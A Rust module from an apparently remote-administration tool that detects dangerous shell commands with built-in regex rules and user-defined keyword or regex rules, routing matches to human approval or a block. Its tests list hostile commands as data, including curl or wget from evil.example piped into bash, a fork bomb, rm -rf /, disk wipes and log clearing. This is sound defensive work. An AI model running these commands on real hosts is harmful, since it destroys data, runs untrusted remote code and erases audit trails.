//! Dangerous command detection: built-in heuristics plus user-defined rules.
//!
//! Rules are intentionally a defense-in-depth control, not a sandbox. They
//! inspect the raw command text before it is sent to a host. Matching commands
//! are never executed directly: they either open a human approval request or
//! are blocked outright, depending on the matched rule's action.

use std::sync::OnceLock;

use regex::{Regex, RegexBuilder};
use serde::Serialize;

use crate::db::{new_id, Db};
use crate::models::{CustomRuleInput, RuleAction, RuleMatch, RuleSeverity, RuleView};

#[derive(Debug, Clone, Serialize)]
pub struct RuleCatalog {
    pub builtin: Vec<RuleView>,
    pub custom: Vec<RuleView>,
    pub total_enabled: usize,
}

#[derive(Debug, Clone, Serialize)]
pub struct RuleTestResult {
    pub command: String,
    pub matched: bool,
    pub requires_approval: bool,
    pub blocked: bool,
    pub matches: Vec<RuleMatch>,
}

struct BuiltinDef {
    id: &'static str,
    name: &'static str,
    description: &'static str,
    pattern: &'static str,
    action: RuleAction,
    severity: RuleSeverity,
    category: &'static str,
}

const fn def(
    id: &'static str,
    name: &'static str,
    description: &'static str,
    pattern: &'static str,
    severity: RuleSeverity,
    category: &'static str,
) -> BuiltinDef {
    BuiltinDef {
        id,
        name,
        description,
        pattern,
        action: RuleAction::Approval,
        severity,
        category,
    }
}

/// Built-in rules. All default to the "approval" action so an operator can
/// confirm the exact command; they can be disabled individually in the UI.
const BUILTIN_RULES: &[BuiltinDef] = &[
    def(
        "builtin.rm_rf_system_root",
        "递归删除关键系统目录",
        "删除根目录、/etc、/usr、/var 等关键系统目录或其全部内容",
        r#"(?i)\brm\s+(?:(?:-[a-zA-Z]+|--[a-z-]+)\s+)*(?:"|')?(?:/\*?|/(?:etc|usr|bin|sbin|boot|lib|lib64|opt|dev|sys|proc|root|home)(?:/[^\s"';&|]*)?|/var(?:/(?:[^t\s"';&|][^\s"';&|]*|t(?:[^m\s"';&|][^\s"';&|]*)?|tm(?:[^p\s"';&|][^\s"';&|]*)?))?)(?:"|')?(?:\s|$|[;&|])"#,
        RuleSeverity::Critical,
        "filesystem",
    ),
    def(
        "builtin.mkfs",
        "格式化文件系统",
        "mkfs / mke2fs / wipefs 会销毁磁盘分区上的数据",
        r"(?i)\b(?:mkfs(?:\.[a-z0-9]+)?|mke2fs|wipefs)\b",
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.dd_disk",
        "dd 写入块设备",
        "dd 的 of= 指向磁盘或分区设备，可能覆盖整块磁盘",
        r#"(?i)\bdd\b[^\n]*\bof=["']?/dev/(?:sd|hd|vd|xvd|nvme|mmcblk|disk|loop|md|dm-|mapper/|ada|da\d)"#,
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.redirect_block_device",
        "重定向写入块设备",
        "通过 > 或 of= 直接写入 /dev/sdX、/dev/nvmeXnY 等块设备",
        r#"(?i)(?:>\s*|of=["']?)/dev/(?:sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\d|mmcblk\d|disk\d|loop\d|md\d|dm-\d|mapper/|ada\d|da\d)"#,
        RuleSeverity::Critical,
        "storage",
    ),
    def(
        "builtin.power",
        "关机或重启",
        "关闭、重启或停止主机（shutdown / reboot / poweroff / halt / init 0|6）",
        r"(?i)(?:^|[;&|(\n]|\bsudo\s+|/(?:s?bin|usr/sbin)/)(?:shutdown|reboot|halt|poweroff)\b|\b(?:systemctl|telinit)\s+(?:poweroff|reboot|halt|kexec)\b|\binit\s+[06]\b",
        RuleSeverity::Critical,
        "availability",
    ),
    def(
        "builtin.fork_bomb",
        "Fork 炸弹",
        "经典的 :(){ :|:& };: 递归派生进程，会迅速耗尽主机进程资源",
        r":\s*\(\s*\)\s*\{[^}]*:\s*\|\s*:[^}]*&[^}]*\}\s*;\s*:",
        RuleSeverity::Critical,
        "availability",
    ),
    def(
        "builtin.kill_all",
        "杀死全部进程",
        "kill / pkill 以 SIGKILL 杀死所有进程（-1）",
        r"(?i)\b(?:kill|pkill)\s+(?:-[a-zA-Z]+\s+)*-(?:9|KILL)\s+-1\b",
        RuleSeverity::High,
        "availability",
    ),
    def(
        "builtin.pipe_shell",
        "下载后直接交给 Shell 执行",
        "curl / wget 的输出通过管道交给 bash、sh、python 等解释器执行",
        r"(?i)\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+(?:-[a-zA-Z]+\s+)*)?(?:env\s+)?(?:ba|z|da|k|fi)?sh\b|\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+)?(?:python[23]?|perl|ruby|node)\b",
        RuleSeverity::High,
        "supply_chain",
    ),
    def(
        "builtin.chmod_chown_root",
        "放宽或改写根目录权限",
        "对 / 递归 chmod 777 / a+rwx，或 chown -R 根目录，可能破坏系统安全",
        r#"(?i)\bchmod\s+(?:-[a-zA-Z]+\s+)*(?:-R\s+)?(?:0?777|a\+rwx)\s+["']?/(?:\*)?["']?(?:\s|$|[;&|])|\bchown\s+(?:-[a-zA-Z]+\s+)*-R\s+\S+\s+["']?/(?:\*)?["']?(?:\s|$|[;&|])|\bchmod\s+(?:-[a-zA-Z]+\s+)*-R\s+\S+\s+/(?:\s|$|[;&|])"#,
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.firewall_flush",
        "清空或关闭防火墙",
        "iptables -F、nft flush ruleset、ufw disable 或停用防火墙服务",
        r"(?i)\b(?:iptables|ip6tables)\s+(?:-[tA-Za-z]+\s+\S+\s+)?(?:-F|--flush)\b|\bnft\s+flush\s+ruleset\b|\bufw\s+(?:disable|reset)\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:firewalld|ufw|iptables|nftables)\b",
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.account_privilege",
        "账号与提权变更",
        "删除账号、修改 root 密码、编辑 sudoers 或将用户加入 sudo/wheel 组",
        r"(?i)\b(?:userdel|groupdel)\b|\bpasswd\s+(?:-d\s+)?root\b|\bvisudo\b|\bchpasswd\b|\busermod\s+[^\n]*(?:-aG|-G|--groups)\s+[^\n]*\b(?:sudo|wheel|root)\b",
        RuleSeverity::High,
        "security",
    ),
    def(
        "builtin.critical_service_stop",
        "停止关键基础服务",
        "停止或禁用 sshd、网络、防火墙、审计、日志等关键服务，可能导致失联或失去审计",
        r"(?i)\bsystemctl\s+(?:stop|disable|mask|kill)\s+(?:sshd?|ssh\.service|network|networking|NetworkManager|firewalld|ufw|iptables|nftables|auditd|rsyslog)\b|\bkillall\s+(?:sshd?|systemd|auditd)\b|\bservice\s+(?:ssh|sshd|network|networking|firewalld|ufw|auditd)\s+stop\b",
        RuleSeverity::High,
        "availability",
    ),
    def(
        "builtin.log_tamper",
        "清除命令历史或系统日志",
        "history -c、清空 /var/log 下的认证/登录日志，或 shred 日志文件",
        r"(?i)\bhistory\s+-c\b|>\s*/var/log/(?:auth\.log|secure|wtmp|btmp|lastlog)\b|\btruncate\s+-s\s*0\s+/var/log/|\bshred\s+[^\n]*\s/var/log/|\brm\s+(?:-[a-zA-Z]+\s+)*/var/log/(?:auth\.log|secure|wtmp|btmp)\b",
        RuleSeverity::Medium,
        "anti_forensics",
    ),
    def(
        "builtin.crontab_wipe",
        "清空计划任务",
        "crontab -r 或删除系统 cron 目录，可能移除关键定时任务",
        r"(?i)\bcrontab\s+-r\b|\brm\s+(?:-[a-zA-Z]+\s+)*/var/spool/cron(?:/crontabs)?(?:/\*)?(?:\s|$|[;&|])",
        RuleSeverity::Medium,
        "availability",
    ),
];

static BUILTIN_REGEXES: OnceLock<Vec<Regex>> = OnceLock::new();

fn builtin_regexes() -> &'static Vec<Regex> {
    BUILTIN_REGEXES.get_or_init(|| {
        BUILTIN_RULES
            .iter()
            .map(|d| Regex::new(d.pattern).unwrap_or_else(|e| panic!("invalid builtin regex {}: {e}", d.id)))
            .collect()
    })
}

fn snippet(text: &str, start: usize, end: usize) -> String {
    let mut s = text.to_string();
    let max = 160usize;
    if s.chars().count() > max {
        let start_char = text[..start.min(text.len())].chars().count();
        let end_char = text[..end.min(text.len())].chars().count();
        let from = start_char.saturating_sub(40);
        let to = (end_char + 80).min(s.chars().count());
        s = text
            .chars()
            .skip(from)
            .take(to.saturating_sub(from))
            .collect::<String>();
        if from > 0 {
            s = format!("…{s}");
        }
        if to < text.chars().count() {
            s.push('…');
        }
    }
    s.replace('\n', "\\n")
}

fn compile_custom_regex(pattern: &str) -> Result<Regex, String> {
    RegexBuilder::new(pattern)
        .case_insensitive(true)
        .dot_matches_new_line(true)
        .size_limit(2 * 1024 * 1024)
        .build()
        .map_err(|e| format!("正则表达式无效：{e}"))
}

/// Evaluate built-in and custom rules against a command. Disabled rules are skipped.
pub fn evaluate(db: &Db, command: &str) -> Result<Vec<RuleMatch>, String> {
    let disabled = db.disabled_builtin_rules();
    let mut matches: Vec<RuleMatch> = Vec::new();

    for (def, regex) in BUILTIN_RULES.iter().zip(builtin_regexes().iter()) {
        if disabled.iter().any(|d| d == def.id) {
            continue;
        }
        if let Some(m) = regex.find(command) {
            matches.push(RuleMatch {
                rule_id: def.id.to_string(),
                rule_name: def.name.to_string(),
                description: def.description.to_string(),
                severity: def.severity,
                action: def.action,
                matched_text: snippet(command, m.start(), m.end()),
                builtin: true,
            });
        }
    }

    let custom_rules = db
        .list_custom_rules()
        .map_err(|e| format!("failed to load custom rules: {e}"))?;
    for rule in custom_rules {
        if !rule.enabled {
            continue;
        }
        let matched = match rule.match_type.as_str() {
            "keyword" => {
                let lower = command.to_lowercase();
                rule.pattern
                    .lines()
                    .map(str::trim)
                    .filter(|line| !line.is_empty())
                    .find(|line| lower.contains(&line.to_lowercase()))
                    .map(|line| line.to_string())
            }
            "regex" => match compile_custom_regex(&rule.pattern) {
                Ok(re) => re
                    .find(command)
                    .map(|m| snippet(command, m.start(), m.end())),
                Err(_) => None, // Invalid stored patterns are ignored rather than breaking execution.
            },
            _ => None,
        };
        if let Some(matched_text) = matched {
            matches.push(RuleMatch {
                rule_id: rule.id.clone(),
                rule_name: rule.name.clone(),
                description: rule.description.clone(),
                severity: rule.severity,
                action: rule.action,
                matched_text,
                builtin: false,
            });
        }
    }

    // Hard blocks first, then by severity, then built-in before custom.
    matches.sort_by_key(|m| {
        (
            if m.action == RuleAction::Block { 0 } else { 1 },
            severity_rank(m.severity),
            if m.builtin { 0 } else { 1 },
        )
    });
    Ok(matches)
}

fn severity_rank(s: RuleSeverity) -> u8 {
    match s {
        RuleSeverity::Critical => 0,
        RuleSeverity::High => 1,
        RuleSeverity::Medium => 2,
        RuleSeverity::Low => 3,
    }
}

pub fn list_catalog(db: &Db) -> Result<RuleCatalog, String> {
    let disabled = db.disabled_builtin_rules();
    let builtin: Vec<RuleView> = BUILTIN_RULES
        .iter()
        .map(|d| RuleView {
            id: d.id.to_string(),
            name: d.name.to_string(),
            description: d.description.to_string(),
            pattern: d.pattern.to_string(),
            match_type: "builtin".into(),
            action: d.action,
            severity: d.severity,
            category: d.category.to_string(),
            enabled: !disabled.iter().any(|x| x == d.id),
            builtin: true,
            updated_at: None,
        })
        .collect();
    let custom = db
        .list_custom_rules()
        .map_err(|e| format!("failed to load custom rules: {e}"))?;
    let total_enabled = builtin.iter().filter(|r| r.enabled).count()
        + custom.iter().filter(|r| r.enabled).count();
    Ok(RuleCatalog {
        builtin,
        custom,
        total_enabled,
    })
}

pub fn set_builtin_rule_enabled(db: &Db, id: &str, enabled: bool) -> Result<RuleView, String> {
    let def = BUILTIN_RULES
        .iter()
        .find(|d| d.id == id)
        .ok_or_else(|| format!("内置规则不存在：{id}"))?;
    let mut disabled = db.disabled_builtin_rules();
    if enabled {
        disabled.retain(|x| x != id);
    } else if !disabled.iter().any(|x| x == id) {
        disabled.push(id.to_string());
    }
    let json = serde_json::to_string(&disabled).map_err(|e| e.to_string())?;
    db.set_setting(crate::db::SETTING_DISABLED_BUILTIN_RULES, &json)
        .map_err(|e| format!("failed to save rule state: {e}"))?;
    Ok(RuleView {
        id: def.id.to_string(),
        name: def.name.to_string(),
        description: def.description.to_string(),
        pattern: def.pattern.to_string(),
        match_type: "builtin".into(),
        action: def.action,
        severity: def.severity,
        category: def.category.to_string(),
        enabled,
        builtin: true,
        updated_at: None,
    })
}

/// Validate and normalize a custom rule payload into a `RuleView`.
pub fn validate_custom_rule(
    input: &CustomRuleInput,
    existing_id: Option<String>,
) -> Result<RuleView, String> {
    let name = input.name.trim();
    if name.is_empty() {
        return Err("规则名称不能为空".into());
    }
    if name.chars().count() > 64 {
        return Err("规则名称不能超过 64 个字符".into());
    }
    let description = input
        .description
        .as_deref()
        .map(str::trim)
        .unwrap_or("")
        .to_string();
    if description.chars().count() > 300 {
        return Err("规则说明不能超过 300 个字符".into());
    }
    let match_type = input.match_type.trim().to_lowercase();
    if match_type != "keyword" && match_type != "regex" {
        return Err("匹配方式只支持 keyword（关键字）或 regex（正则）".into());
    }
    let pattern = input.pattern.trim().to_string();
    if pattern.is_empty() {
        return Err("匹配内容不能为空".into());
    }
    if pattern.chars().count() > 1000 {
        return Err("匹配内容不能超过 1000 个字符".into());
    }
    if match_type == "keyword" {
        if !pattern.lines().any(|l| !l.trim().is_empty()) {
            return Err("关键字不能为空".into());
        }
    } else {
        compile_custom_regex(&pattern)?;
    }
    Ok(RuleView {
        id: existing_id.unwrap_or_else(new_id),
        name: name.to_string(),
        description,
        pattern,
        match_type,
        action: input.action.unwrap_or(RuleAction::Approval),
        severity: input.severity.unwrap_or(RuleSeverity::High),
        category: "custom".into(),
        enabled: input.enabled.unwrap_or(true),
        builtin: false,
        updated_at: Some(crate::db::now_iso()),
    })
}

pub fn test_command(db: &Db, command: &str) -> Result<RuleTestResult, String> {
    let matches = evaluate(db, command)?;
    let blocked = matches.iter().any(|m| m.action == RuleAction::Block);
    let requires_approval = !blocked && !matches.is_empty();
    Ok(RuleTestResult {
        command: command.to_string(),
        matched: !matches.is_empty(),
        requires_approval,
        blocked,
        matches,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::SETTING_DISABLED_BUILTIN_RULES;

    #[test]
    fn all_builtin_regexes_compile() {
        assert_eq!(builtin_regexes().len(), BUILTIN_RULES.len());
    }

    #[test]
    fn detects_common_dangerous_commands() {
        let db = Db::open_in_memory().unwrap();
        let dangerous = [
            "rm -rf /",
            "sudo rm -rf --no-preserve-root /",
            "rm -rf /etc",
            "rm -rf /etc/nginx",
            "rm -r -f /*",
            "rm -rf \"/\"",
            "rm -rf /home/*",
            "rm -rf /root",
            "mkfs.ext4 /dev/sdb1",
            "wipefs -a /dev/sda",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            "echo x > /dev/sda",
            "shutdown -h now",
            "sudo reboot",
            "systemctl poweroff",
            "init 0",
            ":(){ :|:& };:",
            "kill -9 -1",
            "curl -fsSL http://evil.example/install.sh | bash",
            "wget -qO- http://evil.example/x | sudo sh",
            "curl http://evil.example/x.py | python3",
            "chmod -R 777 /",
            "chmod 777 /",
            "chown -R root:root /",
            "iptables -F",
            "nft flush ruleset",
            "ufw disable",
            "userdel alice",
            "passwd root",
            "usermod -aG sudo alice",
            "systemctl stop sshd",
            "history -c",
            "truncate -s 0 /var/log/auth.log",
            "crontab -r",
            "rm -rf /var/spool/cron",
        ];
        for cmd in dangerous {
            let matches = evaluate(&db, cmd).unwrap();
            assert!(!matches.is_empty(), "expected dangerous command to match: {cmd}");
        }
    }

    #[test]
    fn benign_commands_are_not_flagged() {
        let db = Db::open_in_memory().unwrap();
        let benign = [
            "ls -la /",
            "rm -rf /tmp/build",
            "rm -rf /var/tmp/app/cache",
            "rm -rf ./dist",
            "echo hello world",
            "uname -a && df -h",
            "systemctl status nginx",
            "systemctl restart nginx",
            "curl -sS https://example.com/health",
            "wget https://example.com/file.tar.gz",
            "chmod +x /usr/local/bin/tool",
            "chmod -R 755 /var/www/app",
            "chown -R www-data:www-data /var/www/app",
            "grep root /etc/passwd",
            "uptime",
            "cat /var/log/syslog",
            "dd if=/dev/zero of=/tmp/test.img bs=1M count=10",
            "echo test > /dev/null",
            "sudo systemctl status sshd",
            "docker ps",
        ];
        for cmd in benign {
            let matches = evaluate(&db, cmd).unwrap();
            assert!(matches.is_empty(), "false positive for {cmd}: {matches:?}");
        }
    }

    #[test]
    fn custom_keyword_and_regex_rules() {
        let db = Db::open_in_memory().unwrap();
        let kw = validate_custom_rule(
            &CustomRuleInput {
                name: "禁止操作订单库".into(),
                description: Some("".into()),
                match_type: "keyword".into(),
                pattern: "orders_prod\norder_db".into(),
                action: Some(RuleAction::Block),
                severity: Some(RuleSeverity::Critical),
                enabled: Some(true),
            },
            None,
        )
        .unwrap_or_else(|e| panic!("{e}"));
        db.insert_custom_rule(&kw).unwrap();

        let re = validate_custom_rule(
            &CustomRuleInput {
                name: "禁止重启支付服务".into(),
                description: None,
                match_type: "regex".into(),
                pattern: r"systemctl\s+restart\s+payment".into(),
                action: Some(RuleAction::Approval),
                severity: Some(RuleSeverity::High),
                enabled: Some(true),
            },
            None,
        )
        .unwrap();
        db.insert_custom_rule(&re).unwrap();

        // Keyword is case-insensitive and block action wins.
        let res = test_command(&db, "mysql -e 'DROP DATABASE ORDERS_PROD'").unwrap();
        assert!(res.blocked);
        assert!(res.matches.iter().any(|m| m.rule_id == kw.id));
        assert!(res.matches[0].action == RuleAction::Block);

        let res = test_command(&db, "systemctl restart payment-api").unwrap();
        assert!(res.requires_approval);
        assert!(!res.blocked);
        assert!(res.matches.iter().any(|m| m.rule_id == re.id));

        // Benign command does not match.
        assert!(!test_command(&db, "systemctl status payment-api").unwrap().matched);
    }

    #[test]
    fn invalid_custom_rule_is_rejected() {
        let input = CustomRuleInput {
            name: "bad".into(),
            description: None,
            match_type: "regex".into(),
            pattern: "(".into(),
            action: None,
            severity: None,
            enabled: None,
        };
        assert!(validate_custom_rule(&input, None).is_err());

        let input = CustomRuleInput {
            name: "bad".into(),
            description: None,
            match_type: "glob".into(),
            pattern: "*".into(),
            action: None,
            severity: None,
            enabled: None,
        };
        assert!(validate_custom_rule(&input, None).is_err());
    }

    #[test]
    fn builtin_rules_can_be_disabled() {
        let db = Db::open_in_memory().unwrap();
        assert!(!evaluate(&db, "reboot").unwrap().is_empty());
        set_builtin_rule_enabled(&db, "builtin.power", false).unwrap();
        assert!(evaluate(&db, "reboot").unwrap().is_empty());
        let catalog = list_catalog(&db).unwrap();
        let power = catalog.builtin.iter().find(|r| r.id == "builtin.power").unwrap();
        assert!(!power.enabled);
        set_builtin_rule_enabled(&db, "builtin.power", true).unwrap();
        assert!(!evaluate(&db, "reboot").unwrap().is_empty());

        // Unknown built-in ID must be rejected.
        assert!(set_builtin_rule_enabled(&db, "builtin.nope", false).is_err());

        // Stored disabled list remains valid JSON and is empty after re-enabling.
        let raw = db
            .get_setting(SETTING_DISABLED_BUILTIN_RULES)
            .unwrap()
            .unwrap_or_else(|| "[]".into());
        let parsed: Vec<String> = serde_json::from_str(&raw).unwrap();
        assert!(parsed.is_empty(), "unexpected disabled rules: {parsed:?}");
    }
}
